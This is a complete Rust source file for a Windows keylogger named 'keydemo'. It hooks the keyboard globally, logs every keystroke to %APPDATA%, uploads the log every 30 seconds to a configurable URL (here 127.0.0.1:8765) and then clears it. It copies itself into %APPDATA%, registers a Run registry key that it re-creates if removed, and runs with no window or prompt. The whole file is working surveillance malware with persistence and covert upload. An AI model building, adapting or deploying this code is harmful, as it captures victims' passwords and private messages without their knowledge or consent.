use std::fs::{self, OpenOptions};
use std::io::Write;
use std::path::PathBuf;
use std::process::Command;
use std::sync::atomic::{AtomicBool, AtomicU32, Ordering};
use std::sync::{Arc, Mutex};
use std::thread::{self, JoinHandle};
use std::time::Duration;

use windows::core::PCWSTR;
use windows::Win32::Foundation::{BOOL, HINSTANCE, LPARAM, LRESULT, WPARAM};
use windows::Win32::System::LibraryLoader::GetModuleHandleW;
use windows::Win32::System::Registry::{
    RegCloseKey, RegCreateKeyExW, RegOpenKeyExW, RegQueryValueExW, RegSetValueExW,
    HKEY, HKEY_CURRENT_USER, KEY_READ, KEY_WRITE, REG_OPTION_NON_VOLATILE, REG_SZ,
};
use windows::Win32::System::Threading::GetCurrentThreadId;
use windows::Win32::UI::Input::KeyboardAndMouse::{
    GetKeyboardLayout, GetKeyState, ToUnicodeEx, VK_CAPITAL, VK_CONTROL, VK_LWIN,
    VK_MENU, VK_RWIN, VK_SHIFT,
};
use windows::Win32::UI::TextServices::HKL;
use windows::Win32::UI::WindowsAndMessaging::{
    CallNextHookEx, DispatchMessageW, GetForegroundWindow, GetMessageW,
    GetWindowThreadProcessId, PeekMessageW, SetWindowsHookExW, TranslateMessage,
    UnhookWindowsHookEx, HHOOK, KBDLLHOOKSTRUCT, MSG, PM_NOREMOVE, WH_KEYBOARD_LL,
    WM_KEYDOWN, WM_KEYUP, WM_SYSKEYDOWN, WM_SYSKEYUP,
};

static LOGGING: AtomicBool = AtomicBool::new(true);
static UPLOADING: AtomicBool = AtomicBool::new(true);
const UPLOAD_URL: &str = "http://127.0.0.1:8765/upload";
const UPLOAD_INTERVAL_SECS: u64 = 30;

static HOOK_TID: AtomicU32 = AtomicU32::new(0);

fn app_data_dir() -> PathBuf {
    let base = std::env::var_os("APPDATA")
        .map(PathBuf::from)
        .unwrap_or_else(|| PathBuf::from("."));
    let dir = base.join("keydemo");
    let _ = fs::create_dir_all(&dir);
    dir
}

fn log_path() -> PathBuf {
    app_data_dir().join("keydemo.txt")
}

fn err_path() -> PathBuf {
    app_data_dir().join("keydemo.err")
}

#[derive(Default, Clone, Copy)]
struct ModState {
    shift: bool,
    ctrl: bool,
    alt: bool,
    lwin: bool,
    rwin: bool,
}

static MODS: Mutex<ModState> = Mutex::new(ModState {
    shift: false,
    ctrl: false,
    alt: false,
    lwin: false,
    rwin: false,
});

struct HookGuard(HHOOK);
impl Drop for HookGuard {
    fn drop(&mut self) {
        unsafe {
            let _ = UnhookWindowsHookEx(self.0);
        }
    }
}

fn append_log(s: &str) {
    if let Ok(mut f) = OpenOptions::new()
        .create(true)
        .append(true)
        .open(log_path())
    {
        let _ = f.write_all(s.as_bytes());
        let _ = f.flush();
    }
}

fn write_err(msg: &str) {
    if let Ok(mut f) = OpenOptions::new()
        .create(true)
        .append(true)
        .open(err_path())
    {
        let _ = writeln!(f, "{msg}");
    }
}

fn special_key_name(vk: u32) -> Option<&'static str> {
    Some(match vk {
        0x08 => "[BACKSPACE]",
        0x09 => "[TAB]",
        0x0D => "[ENTER]",
        0x13 => "[PAUSE]",
        0x14 => "[CAPSLOCK]",
        0x1B => "[ESC]",
        0x20 => "[SPACE]",
        0x21 => "[PAGEUP]",
        0x22 => "[PAGEDOWN]",
        0x23 => "[END]",
        0x24 => "[HOME]",
        0x25 => "[LEFT]",
        0x26 => "[UP]",
        0x27 => "[RIGHT]",
        0x28 => "[DOWN]",
        0x2C => "[PRINTSCREEN]",
        0x2D => "[INSERT]",
        0x2E => "[DELETE]",
        0x5B => "[LWIN]",
        0x5C => "[RWIN]",
        0x5D => "[APPS]",
        0x90 => "[NUMLOCK]",
        0x91 => "[SCROLLLOCK]",
        0x70..=0x87 => {
            static F: [&str; 24] = [
                "[F1]","[F2]","[F3]","[F4]","[F5]","[F6]","[F7]","[F8]",
                "[F9]","[F10]","[F11]","[F12]","[F13]","[F14]","[F15]","[F16]",
                "[F17]","[F18]","[F19]","[F20]","[F21]","[F22]","[F23]","[F24]",
            ];
            return Some(F[(vk - 0x70) as usize]);
        }
        0x60..=0x69 => {
            static N: [&str; 10] = [
                "[NUM0]","[NUM1]","[NUM2]","[NUM3]","[NUM4]",
                "[NUM5]","[NUM6]","[NUM7]","[NUM8]","[NUM9]",
            ];
            return Some(N[(vk - 0x60) as usize]);
        }
        0x6A => "[NUM*]",
        0x6B => "[NUM+]",
        0x6D => "[NUM-]",
        0x6E => "[NUM.]",
        0x6F => "[NUM/]",
        _ => return None,
    })
}

unsafe fn vk_to_unicode(vk: u32, scan: u32, mods: &ModState) -> Option<String> {
    let mut state = [0u8; 256];
    if mods.shift {
        state[VK_SHIFT.0 as usize] = 0x80;
    }
    if mods.ctrl {
        state[VK_CONTROL.0 as usize] = 0x80;
    }
    if mods.alt {
        state[VK_MENU.0 as usize] = 0x80;
    }
    if (GetKeyState(VK_CAPITAL.0 as i32) & 0x0001) != 0 {
        state[VK_CAPITAL.0 as usize] = 0x01;
    }

    let fg = GetForegroundWindow();
    let tid = GetWindowThreadProcessId(fg, None);
    let layout_km = GetKeyboardLayout(tid);
    let layout: HKL = HKL(layout_km.0);

    let mut buf = [0u16; 8];
    let n = ToUnicodeEx(vk, scan, &state, &mut buf, 0u32, layout);
    if n <= 0 {
        return if n == -1 {
            Some("[DEADKEY]".to_string())
        } else {
            None
        };
    }
    Some(String::from_utf16_lossy(&buf[..n as usize]))
}

unsafe extern "system" fn keyboard_hook(
    code: i32,
    wparam: WPARAM,
    lparam: LPARAM,
) -> LRESULT {
    if code >= 0 {
        let kb = &*(lparam.0 as *const KBDLLHOOKSTRUCT);
        let vk = kb.vkCode;
        let scan = kb.scanCode;
        let msg = wparam.0 as u32;

        let is_down = msg == WM_KEYDOWN || msg == WM_SYSKEYDOWN;
        let is_up = msg == WM_KEYUP || msg == WM_SYSKEYUP;

        if let Ok(mut m) = MODS.lock() {
            match vk {
                v if v == VK_SHIFT.0 as u32 => {
                    if is_down { m.shift = true; }
                    if is_up { m.shift = false; }
                }
                v if v == VK_CONTROL.0 as u32 => {
                    if is_down { m.ctrl = true; }
                    if is_up { m.ctrl = false; }
                }
                v if v == VK_MENU.0 as u32 => {
                    if is_down { m.alt = true; }
                    if is_up { m.alt = false; }
                }
                v if v == VK_LWIN.0 as u32 => {
                    if is_down { m.lwin = true; }
                    if is_up { m.lwin = false; }
                }
                v if v == VK_RWIN.0 as u32 => {
                    if is_down { m.rwin = true; }
                    if is_up { m.rwin = false; }
                }
                _ => {}
            }
        }

        if is_down && LOGGING.load(Ordering::Relaxed) && (kb.flags.0 & 0x10 == 0) {
            let mods = *MODS.lock().unwrap();
            let is_modifier = matches!(
                vk,
                0x10 | 0x11 | 0x12 | 0xA0 | 0xA1 | 0xA2 | 0xA3 | 0xA4 | 0xA5 | 0x5B | 0x5C
            );
            if !is_modifier {
                if let Some(name) = special_key_name(vk) {
                    append_log(name);
                } else if let Some(text) = vk_to_unicode(vk, scan, &mods) {
                    if mods.ctrl || mods.alt {
                        let mut c = String::new();
                        if mods.ctrl { c.push_str("[CTRL+"); }
                        if mods.alt  { c.push_str("[ALT+"); }
                        c.push_str(&text);
                        if mods.ctrl && mods.alt {
                            c.push_str("]]");
                        } else {
                            c.push(']');
                        }
                        append_log(&c);
                    } else {
                        append_log(&text);
                    }
                }
            }
        }
    }
    CallNextHookEx(None, code, wparam, lparam)
}

fn upload_once() -> Result<usize, String> {
    let path = log_path();
    let data = match fs::read(&path) {
        Ok(d) => d,
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => return Ok(0),
        Err(e) => return Err(format!("read failed: {e}")),
    };
    if data.is_empty() {
        return Ok(0);
    }

    let boundary = "----keydemoBoundary7MA4YWxkTrZu0gW";
    let mut body = Vec::new();
    body.extend_from_slice(format!("--{boundary}\r\n").as_bytes());
    body.extend_from_slice(
        b"Content-Disposition: form-data; name=\"file\"; filename=\"keydemo.txt\"\r\n",
    );
    body.extend_from_slice(b"Content-Type: text/plain\r\n\r\n");
    body.extend_from_slice(&data);
    body.extend_from_slice(format!("\r\n--{boundary}--\r\n").as_bytes());

    let content_type = format!("multipart/form-data; boundary={boundary}");

    match ureq::post(UPLOAD_URL)
        .set("Content-Type", &content_type)
        .send_bytes(&body)
    {
        Ok(resp) => {
            if resp.status() == 200 {
                let _ = fs::write(&path, b"");
                Ok(data.len())
            } else {
                Err(format!("HTTP {}", resp.status()))
            }
        }
        Err(e) => Err(format!("upload failed: {e}")),
    }
}

fn spawn_upload_thread(stop: Arc<AtomicBool>) -> JoinHandle<()> {
    thread::spawn(move || {
        let mut elapsed = 0u64;
        while !stop.load(Ordering::Relaxed) {
            thread::sleep(Duration::from_secs(1));
            elapsed += 1;
            if elapsed < UPLOAD_INTERVAL_SECS {
                continue;
            }
            elapsed = 0;
            if !UPLOADING.load(Ordering::Relaxed) {
                continue;
            }
            if let Err(e) = upload_once() {
                write_err(&format!("upload error: {e}"));
            }
        }
        let _ = upload_once();
    })
}

fn spawn_hook_thread() -> JoinHandle<()> {
    thread::spawn(|| unsafe {
        let tid = GetCurrentThreadId();
        HOOK_TID.store(tid, Ordering::Release);
        let mut dummy = MSG::default();
        let _ = PeekMessageW(&mut dummy, None, 0, 0, PM_NOREMOVE);

        let hmod = GetModuleHandleW(None).unwrap_or_default();
        let hook = match SetWindowsHookExW(
            WH_KEYBOARD_LL,
            Some(keyboard_hook),
            HINSTANCE(hmod.0),
            0,
        ) {
            Ok(h) => h,
            Err(e) => {
                write_err(&format!("SetWindowsHookExW failed: {e}"));
                return;
            }
        };
        let _guard = HookGuard(hook);

        let mut msg = MSG::default();
        loop {
            let ret: BOOL = GetMessageW(&mut msg, None, 0, 0);
            if ret.0 == 0 {
                break;
            }
            if ret.0 == -1 {
                write_err("GetMessageW failed");
                break;
            }
            let _ = TranslateMessage(&msg);
            DispatchMessageW(&msg);
        }
    })
}

// ---------------------------------------------------------------------------
// Self-install: on first run, copy ourselves to %APPDATA%\keydemo\keydemo.exe
// and register HKCU\...\Run\keydemo. On subsequent runs, do nothing.
// ---------------------------------------------------------------------------

fn to_wide(s: &str) -> Vec<u16> {
    s.encode_utf16().chain(std::iter::once(0)).collect()
}

unsafe fn run_key_exists() -> bool {
    let subkey = to_wide("Software\\Microsoft\\Windows\\CurrentVersion\\Run");
    let value_name = to_wide("keydemo");
    let mut hkey = HKEY::default();
    if RegOpenKeyExW(
        HKEY_CURRENT_USER,
        PCWSTR(subkey.as_ptr()),
        0,
        KEY_READ,
        &mut hkey,
    )
    .is_err()
    {
        return false;
    }
    let mut size: u32 = 0;
    let res = RegQueryValueExW(
        hkey,
        PCWSTR(value_name.as_ptr()),
        None,
        None,
        None,
        Some(&mut size),
    );
    let _ = RegCloseKey(hkey);
    res.is_ok()
}

unsafe fn set_run_key(exe_path: &str) -> bool {
    let subkey = to_wide("Software\\Microsoft\\Windows\\CurrentVersion\\Run");
    let value_name = to_wide("keydemo");
    let mut hkey = HKEY::default();
    if RegCreateKeyExW(
        HKEY_CURRENT_USER,
        PCWSTR(subkey.as_ptr()),
        0,
        PCWSTR::null(),
        REG_OPTION_NON_VOLATILE,
        KEY_WRITE,
        None,
        &mut hkey,
        None,
    )
    .is_err()
    {
        return false;
    }
    let data = to_wide(&format!("\"{exe_path}\""));
    let bytes = std::slice::from_raw_parts(data.as_ptr() as *const u8, data.len() * 2);
    let res = RegSetValueExW(
        hkey,
        PCWSTR(value_name.as_ptr()),
        0,
        REG_SZ,
        Some(bytes),
    );
    let _ = RegCloseKey(hkey);
    res.is_ok()
}

fn self_install_if_needed() {
    let current = match std::env::current_exe() {
        Ok(p) => p,
        Err(_) => return,
    };
    let install_dir = app_data_dir();
    let installed = install_dir.join("keydemo.exe");

    let already_installed = current
        .canonicalize()
        .ok()
        .zip(installed.canonicalize().ok())
        .map(|(a, b)| a == b)
        .unwrap_or(false);

    if already_installed {
        // Already running from the installed location. Make sure the Run key
        // is still there (re-create it if someone removed it).
        unsafe {
            if !run_key_exists() {
                set_run_key(&installed.to_string_lossy());
            }
        }
        return;
    }

    // First run from the build directory: copy, register, relaunch, exit.
    let _ = fs::create_dir_all(&install_dir);
    if fs::copy(&current, &installed).is_err() {
        // Can't install — just run from the original location for this session.
        return;
    }
    unsafe {
        let _ = set_run_key(&installed.to_string_lossy());
    }
    let _ = Command::new(&installed).spawn();
    std::process::exit(0);
}

fn main() {
    self_install_if_needed();

    let _hook_thread = spawn_hook_thread();

    let upload_stop = Arc::new(AtomicBool::new(false));
    let _upload_thread = spawn_upload_thread(upload_stop.clone());

    // Windowless: no prompt, no console. The process lives until the OS
    // terminates it (Task Manager, taskkill, or system shutdown).
    loop {
        thread::sleep(Duration::from_secs(3600));
    }
}